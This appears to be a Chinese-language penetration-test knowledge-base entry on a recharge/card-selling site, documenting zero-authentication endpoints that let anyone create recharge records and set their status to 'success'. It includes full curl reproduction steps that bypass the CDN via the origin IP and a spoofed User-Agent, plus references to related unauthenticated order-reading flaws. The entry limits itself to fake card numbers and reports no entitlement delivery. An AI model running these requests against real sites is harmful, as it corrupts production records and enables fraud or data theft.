# /api/rc/verify + /api/rc/update-status 零鉴权充值记录写入与客户端自报状态（兑现面为空）

## 适用场景
自研代充/发卡站的「充值验证记录（recharge record）」域。前端兑换流程为：`POST /api/rc/verify` 建充值验证记录 → 轮询 `POST /api/cards/status` → 观察到 `card.status=used`（且 `pending_recharge_status=completed` / `use_task_status=succeeded` / `used_at` 非空）后，回调 `POST /api/rc/update-status` 把记录状态写成 `success`；失败分支写 `failed`。

这两个接口都**没有**会话/Token/签名/访客头校验，也没有卡号真实性校验：任意字符串 + 任意合法邮箱即可凭空在生产库创建充值记录，并可由客户端把状态推到 `success`。

同类设计自查点：前端若存在 `rc/verify`、`rc/update-status`、`recharge/verify`、`recharge/status` 这类「先建记录、后回写状态」的两段式接口，重点看它是不是只按 `recharge_id` 改库、以及响应里有没有真正的权益字段。

## 前置条件
- 已知源站 IP 与对外域名（需 IP + `Host` 头直连绕过 CDN/Cloudflare）；TLS 用 `-k`。
- **必须带浏览器 UA**：该源站前置层按 User-Agent 分流，curl 默认 UA 会对任意路径返回 `200 / 16B {"success":true}` 伪成功，是本条最常见的假阳性来源（详见 kb `how2cs-origin-ua-dispatch-catchall-fake-success`）。
- 全程 `curl --noproxy '*'`：本类目标走 mitm/平台代理会被改写或 TLS EOF（假阴性）。
- 零账号、零 Cookie、零 Token、零签名、零 `X-Visitor-Id`。
- 只用**假卡号**（自定义前缀 + 随机数字）与保留域邮箱（`example.com`），不要使用任何真实样例卡/他人兑换凭证。

## 复现步骤

```bash
IP='<ORIGIN_IP>'; H='<DOMAIN>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
CARD='ZZQTEST<随机数字>'; MAIL='zzq<随机数字>@example.com'
J='Content-Type: application/json'
```

### 0) 信道自检（每轮首尾各一次，防降级）
```bash
curl -sS -k --noproxy '*' -A "$UA" "https://$IP/api/order/prices" -H "Host: $H" \
  -w '\n[http=%{http_code} %{size_download}B]\n'
# 期望 200 / 824B 业务 JSON（含 amount / gptpro_amount / gptplus_amount / team_amount / points_products）
# 16B {"success":true} → UA 被前置层分流；207B → nginx 拦截页/通道降级；先修通道再判
```

### 1) ★核心：零鉴权凭空创建充值记录
```bash
curl -sS -k --noproxy '*' -A "$UA" -X POST "https://$IP/api/rc/verify" \
  -H "Host: $H" -H "$J" \
  --data "{\"card_key\":\"$CARD\",\"email\":\"$MAIL\",\"type\":\"first\",\"supplier_channel\":\"self\"}" \
  -w '\n[http=%{http_code} %{size_download}B]\n'
# 命中：200 / 160B
# {"code":200,"message":"充值验证记录创建成功","recharge_id":"CZ<yyyymmdd><16位>","recharge_no":"<同上>"}
```
判据：返回 `code=200` + `recharge_id`/`recharge_no`，且服务端对 `card_key` 不做任何真实性校验（假卡号照样建单）。

### 2) ★核心：零鉴权状态自报（pending → success）
```bash
RID='<上一步的 recharge_id>'
curl -sS -k --noproxy '*' -A "$UA" -X POST "https://$IP/api/rc/update-status" \
  -H "Host: $H" -H "$J" \
  --data "{\"recharge_id\":\"$RID\",\"status\":\"success\"}" \
  -w '\n[http=%{http_code} %{size_download}B]\n'
# 命中：200 / 74B
# {"code":200,"message":"充值状态更新成功"}
```
必须做 **xxd / 字节核对**：响应体只应有 `code`、`message` 两个键；响应头无 `Set-Cookie`，正文无发货标记、兑换凭证、下载链接、跳转地址。这是判定「只是落库、没有业务兑现」的关键证据。

### 3) 正向证据：状态机单向不可变更（重放被拒）
```bash
# 同一 RID 再推一次 success
# → 400 / 145B {"code":400,"message":"充值记录状态不可变更: ID=<RID>, 当前状态=success"}
```
说明第一次确实写进了库，而不是纯回显的空实现。

### 4) 正向证据：存在性校验真实查库
```bash
curl ... --data '{"recharge_id":"CZ<yyyymmdd>ZZQFAKE0000","status":"success"}'
# → 400 / 94B {"code":400,"message":"充值记录不存在: ID=CZ...ZZQFAKE0000"}
```

### 5) ★兑现面判据：假卡是否进入发卡卡库
```bash
curl -sS -k --noproxy '*' -A "$UA" -X POST "https://$IP/api/rc/meta" \
  -H "Host: $H" -H "$J" --data "{\"k\":\"$CARD\"}"
# 命中：200 / 27B {"code":200,"p":0,"t":"x"}
# 真卡基线：p:1 / t:a（p=是否在卡库，t=卡状态）
```
`p:0` 即该假卡**未进入发卡卡库** —— 自报 `success` 没有凭空铸出任何卡/权益。同时在前端 chunk 里确认 `update-status` 的唯一调用点是轮询 `/api/cards/status` 后的结果回写（不是发货触发器），权益对象由用户自带，平台侧不发卡。

## 判据汇总（缺一不可）
1. `/api/order/prices` 200/824B 业务 JSON（通道未降级，排除伪成功桩）。
2. 零凭据 POST `/api/rc/verify` → 200 + `recharge_id`/`recharge_no`，假卡号 + example 邮箱即可建单。
3. 零凭据 POST `/api/rc/update-status` → 200 + 74B 仅 `code`/`message`，无 Set-Cookie、无权益字段。
4. 同 ID 重放 → 400「状态不可变更」，伪造 ID → 400「充值记录不存在」（证明真实落库 + 真实查库）。
5. `/api/rc/meta` 对该假卡返回 `p:0`（真卡为 `p:1`），即无发卡/无兑现。

## 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 任意路径 200/16B `{"success":true}` | 前置层按 UA 分流，curl 默认 UA 被喂假成功 → 换浏览器 UA |
| `404 / 207B` Flask 原生页 | 前置层周期性抖动，不是路由不存在 → 对同一路由按 1s 递增重试（至多 8 次），并用 `/api/order/prices` 824B 自检 |
| HTTP 000 / TLS RST | 域名直连被重置 → 改 `https://<ORIGIN_IP>` + `Host: <DOMAIN>`，且 `--noproxy '*'` |
| `400 充值记录状态不可变更` | 该 `recharge_id` 已是 `success`，状态单向不可回退 → 重新建一条新记录 |
| `400 充值记录不存在` | ID 抄错（大小写/日期段）或上一步没真正建单 |
| `/api/rc/meta` 返回 `p:1` | 用的是真实有效卡号 → 立即作废样本，改用假卡号重做 |
| `/api/rc/verify` 返回字段校验错误 | `email` 需为合法格式；`type`/`supplier_channel` 按前端 chunk 的原值传 |

## 影响边界（如实）
- 已实证：零鉴权可在生产库创建充值记录并把状态由 `pending` 推为 `success` —— 可污染充值记录表、伪造「充值成功」状态。
- 已实证：`update-status` 响应只有 `code`/`message`，无任何权益/发货字段；假卡在 `/api/rc/meta` 仍 `p:0`，未进入发卡卡库；前端 chunk 证实该端点是结果上报而非发货触发。**业务兑现面为空。**
- 未实证（且不应在本边界内实证）：对真实有效卡是否触发后台发货 —— 该验证需要使用真实样例卡，属禁止动作。

## 证伪条件
若同一假卡记录在任意后台/前端查询中显示已发货、出现兑换凭证或权益字段，或 `update-status` 响应出现 `code`/`message` 之外的任何键，则本条「无业务兑现」结论不成立，需重新定级。

## 同源串联（同一目标的其他已验证面）
- `POST /api/order/query` 零鉴权 + 无归属校验，仅凭 11 位手机号批量读订单（含 `card_key`）→ kb `how2cs-order-query-zeroauth-no-ownership-cardkey`
- `POST /api/order/switch-payment-channel` 零鉴权重建支付单（`payment_no` 后缀自增）→ kb `how2cs-switch-payment-channel-zeroauth-revive-closed-order`
- 源站 UA 分流伪成功（必读的假阳性坑）→ kb `how2cs-origin-ua-dispatch-catchall-fake-success`